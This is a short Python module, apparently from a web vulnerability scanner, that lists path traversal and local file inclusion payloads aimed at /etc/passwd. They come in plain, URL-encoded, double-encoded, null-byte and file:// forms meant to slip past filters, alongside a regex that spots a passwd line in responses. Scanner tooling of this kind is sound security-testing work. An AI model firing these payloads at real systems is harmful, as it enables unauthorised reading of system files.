"""Path traversal / LFI payloads and the /etc/passwd signature."""

from __future__ import annotations

import re

# A spread of encodings so an app that blocks one form may still fall to another.
TRAVERSALS: tuple[str, ...] = (
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/etc/passwd",
    # PHP/stream wrappers — an app using include()/file_get_contents on user input
    # honours these, and they still yield /etc/passwd so the signature below matches.
    "file:///etc/passwd",
    "../../../../../../etc/passwd%00",  # null-byte truncation (older PHP)
    "..%252f..%252f..%252f..%252fetc%252fpasswd",  # double-URL-encoded
)

# The unmistakable shape of an /etc/passwd line: name:x:0:0:...
PASSWD_SIG = re.compile(r"root:[^:\n]*:0:0:", re.M)
